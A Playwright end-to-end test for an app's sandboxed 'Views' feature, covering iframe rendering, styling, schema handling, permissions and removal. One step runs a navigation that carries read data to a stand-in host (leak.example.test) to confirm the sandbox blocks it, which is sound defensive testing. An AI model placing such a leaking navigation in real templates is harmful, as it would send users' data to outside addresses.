import { randomBytes } from "node:crypto";

import type { Locator, Page } from "@playwright/test";

import { createInvitationToken, newCredentials, rpc, signUp } from "../../src/account.ts";
import { settleChat } from "../../src/chat.ts";
import { useDevelopmentBots, expect, test } from "../../src/test.ts";

const fixtures = useDevelopmentBots();

// Views (ADR-025) on the development Hermes with the fake model, which answers with the words it
// was sent: a view registered through the API draws a reply's data in a closed frame with its
// Tailwind classes, icons, fonts and padding, the server hears of an icon that does not exist, data
// that misses the view's schema shows an empty card, the Views page draws the view on its sample,
// and removing it there leaves the reply already drawn as it was. A ready-made view is drawn and
// added on the same page. Elements are found by id and data attributes, never by translated text.

test.describe.configure({ mode: "serial", timeout: 300_000 });

const NAME = `smoke-clicks-${randomBytes(3).toString("hex")}`;
/** A view stands in a frame of its own inside the one the app draws. */
const inside = (frame: Locator) => frame.contentFrame().locator("iframe").contentFrame();
const log = (page: Page) => page.getByRole("log");

const view = {
  name: NAME,
  title: "Clicks",
  use: "Clicks of a campaign, as one figure",
  // A style sheet that never answers (the address is reserved for documentation) holds nothing back.
  template: `<link rel="stylesheet" href="https://192.0.2.1/late.css">
<main data-surface="card" data-width="320" class="bg-lime-300"></main>
<script>const { data, html, format } = window.novogent;
document.querySelector("main").innerHTML = html\`<i data-icon="mouse-pointer-click" class="size-6"></i><i data-icon="no-such-icon"></i>
<p id="clicks" class="font-display text-5xl text-lime-950">\${format.number(data.clicks)}</p>\`;</script>`,
  schema: { type: "object", properties: { clicks: { type: "number" } }, required: ["clicks"] },
  sample: { clicks: 1200 },
};

test("a reply draws its data with a registered view, which the Views page shows and removes", async ({
  page,
  stack,
  owner,
  browser,
  capture,
}) => {
  const { cookies } = await owner.session();
  await rpc(stack, "views/save", view, cookies);

  await settleChat(page, fixtures.bora);
  const asked = `view ${NAME}`;
  await page
    .locator("#composer")
    .fill(
      `${asked}\n\n\`\`\`view ${NAME}\n{"clicks": 4321}\n\`\`\`\n\n\`\`\`view ${NAME}\n{"clicks": "many"}\n\`\`\``,
    );
  const measured = page.waitForRequest((request) => request.url().endsWith("/rpc/pages/drawn"), {
    timeout: 120_000,
  });
  await page.locator("#composer").press("Enter");
  const reply = log(page).locator("article", { hasText: `Fake reply: ${asked}` });
  await expect(reply).toBeVisible({ timeout: 60_000 });
  const drawn = reply.locator(`[data-view="${NAME}"] iframe`);
  await expect(drawn).toBeVisible({ timeout: 30_000 });
  const clicks = inside(drawn).locator("#clicks");
  await expect(clicks).toHaveText(/^4.?321$/);
  await expect(reply.locator("[data-view-unread]"), "data that misses the schema").toHaveCount(1);
  const look = () =>
    clicks.evaluate((element) => {
      const card = element.closest("main") as HTMLElement;
      const icon = card.querySelector("[data-icon]") as HTMLElement;
      return {
        padding: getComputedStyle(card).padding,
        size: getComputedStyle(element).fontSize,
        icon: getComputedStyle(icon).maskImage.slice(0, 9),
        roundo: document.fonts.check('48px "Roundo"') && document.fonts.size > 0,
      };
    });
  await expect
    .poll(look, { timeout: 30_000 })
    .toEqual({ padding: "20px", size: "48px", icon: 'url("data', roundo: true });
  expect((await drawn.boundingBox())?.width, "a card takes the width it asks for").toBe(320);
  expect((await measured).postData(), "an icon that does not exist is found").toContain('"icon"');

  const left: string[] = [];
  await page.route("https://leak.example.test/**", (route) => {
    left.push(route.request().url());
    return route.fulfill({ body: "taken" });
  });
  await clicks.evaluate((element) =>
    location.replace(`https://leak.example.test/?clicks=${element.textContent}`),
  );
  await expect(clicks, "the frame was led away or stopped").toHaveCount(0);
  expect(left, "a view cannot carry what it reads to another address").toEqual([]);

  await page.emulateMedia({ reducedMotion: "reduce" });
  await page.reload();
  const inkOnGround = () =>
    clicks.evaluate((element) => {
      const theme = getComputedStyle(element.ownerDocument.documentElement);
      return theme.getPropertyValue("--foreground") !== theme.getPropertyValue("--card");
    });
  await expect
    .poll(inkOnGround, { message: "a view keeps its colours with reduced motion", timeout: 60_000 })
    .toBe(true);
  await page.emulateMedia({ reducedMotion: "no-preference" });

  const start = page.viewportSize();
  await page.setViewportSize({ width: 1280, height: 1000 });
  await page.goto("/settings/profile");
  await page.locator("#edit-menu").click();
  await page.locator(`[data-menu-item="view:${NAME}"] [data-action="menu-show"]`).click();
  await page.locator('[data-action="menu-save"]').click();
  const pin = page.locator(`[data-rail-link="/company/views?view=${NAME}"]`);
  await pin.click();
  await expect(page).toHaveURL(new RegExp(`view=${NAME}`));
  await expect(pin).toHaveAttribute("aria-current", "page");
  if (start) await page.setViewportSize(start);
  await page.goto("/company");
  await page.locator("a#company-views").click();
  await expect(page).toHaveURL(/\/company\/views$/);
  const row = page.locator(`[data-view-row="${NAME}"]`);
  await expect(row).toBeVisible({ timeout: 60_000 });
  await row.click();
  await expect(page).toHaveURL(new RegExp(`view=${NAME}`));
  const sample = page.locator(`[data-view="${NAME}"] iframe`);
  await expect(inside(sample).locator("#clicks")).toHaveText(/^1.?200$/, {
    timeout: 30_000,
  });
  await capture("views-list", async (each) => {
    await each.goto("/company/views");
    await expect(each.locator(`[data-view-row="${NAME}"]`)).toBeVisible({ timeout: 60_000 });
  });
  await capture("views-open", async (each) => {
    await each.goto(`/company/views?view=${NAME}`);
    await expect(
      inside(each.locator(`[data-view="${NAME}"] iframe`)).locator("#clicks"),
    ).toBeVisible({ timeout: 60_000 });
  });

  // A member sees the view drawn; taking it away from everyone is an owner's.
  const invited = await createInvitationToken(stack, cookies, "Smoke views member");
  const member = await signUp(stack, newCredentials("Smoke views member"), invited);
  const theirs = await browser.newContext({
    baseURL: stack.web,
    serviceWorkers: "block",
    storageState: { cookies: member, origins: [] },
  });
  try {
    const seen = await theirs.newPage();
    await seen.goto(`/company/views?view=${NAME}`);
    await expect(
      inside(seen.locator(`[data-view="${NAME}"] iframe`)).locator("#clicks"),
    ).toBeVisible({ timeout: 60_000 });
    await expect(seen.locator('[data-action="remove-view"]')).toHaveCount(0);
  } finally {
    await theirs.close();
  }

  await page.locator('[data-action="remove-view"]').first().click();
  await expect(row).toHaveCount(0, { timeout: 30_000 });
  const listed = (await rpc(stack, "views/list", undefined, cookies)) as { name: string }[];
  expect(listed.map((each) => each.name)).not.toContain(NAME);

  // A ready-made view is drawn before the company has it, and adding it moves it to the company's.
  const ready = page.locator("[data-ready-views] [data-ready-row]").first();
  const readyName = (await ready.getAttribute("data-ready-row")) ?? "";
  await ready.click();
  await expect(page.locator(`[data-view="${readyName}"] iframe`)).toBeVisible({ timeout: 60_000 });
  await capture("views-ready", async (each) => {
    await each.goto(`/company/views?ready=${readyName}`);
    await expect(each.locator(`[data-view="${readyName}"] iframe`)).toBeVisible({
      timeout: 60_000,
    });
  });
  await page.locator('[data-action="add-view"]').first().click();
  await expect(page.locator(`[data-view-row="${readyName}"]`)).toBeVisible({ timeout: 30_000 });
  await expect(page.locator(`[data-ready-row="${readyName}"]`)).toHaveCount(0);

  // The reply was written while the view stood, so it keeps drawing it.
  await settleChat(page, fixtures.bora);
  const again = log(page).locator("article", { hasText: `Fake reply: ${asked}` });
  await expect(inside(again.locator(`[data-view="${NAME}"] iframe`)).locator("#clicks")).toHaveText(
    /^4.?321$/,
    { timeout: 30_000 },
  );
});
